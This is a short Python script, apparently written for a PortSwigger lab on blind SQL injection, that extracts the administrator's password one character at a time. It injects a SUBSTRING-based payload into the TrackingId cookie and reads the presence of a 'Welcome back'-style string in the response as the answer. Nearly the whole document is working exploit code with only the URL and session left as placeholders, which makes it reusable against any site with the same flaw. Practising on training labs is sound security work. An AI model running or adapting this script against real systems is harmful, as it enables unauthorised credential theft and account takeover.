#############################################################################################
#############################################################################################
####
#### Simplest script, used in blind SQLi that uses specific string as this lab:
#### https://portswigger.net/web-security/sql-injection/blind/lab-conditional-responses
####
#############################################################################################
#############################################################################################

import requests

url = "[URL-COMES-HERE]"
message_goal = "[EXPECTED-STRING-HERE (in the lab cited is 'Welcome back' )]"

alphanumericals = "abcdefghijklmnopqrstuvwxyz0123456789"

password = ""

for i in range(1, 21):
    for char in alphanumericals:
        sql_injection = f"' OR SUBSTRING((SELECT password FROM users WHERE username = 'administrator'), {i}, 1) = '{char}'--"
        cookies = {
            "TrackingId": f"{sql_injection}",
            "session": "[SESSION-COMES-HERE]"
        }

        response = requests.get(url, cookies=cookies)

        if message_goal in response.text:
            password += char
            print(f"{i} - {char}")
            break

print(password)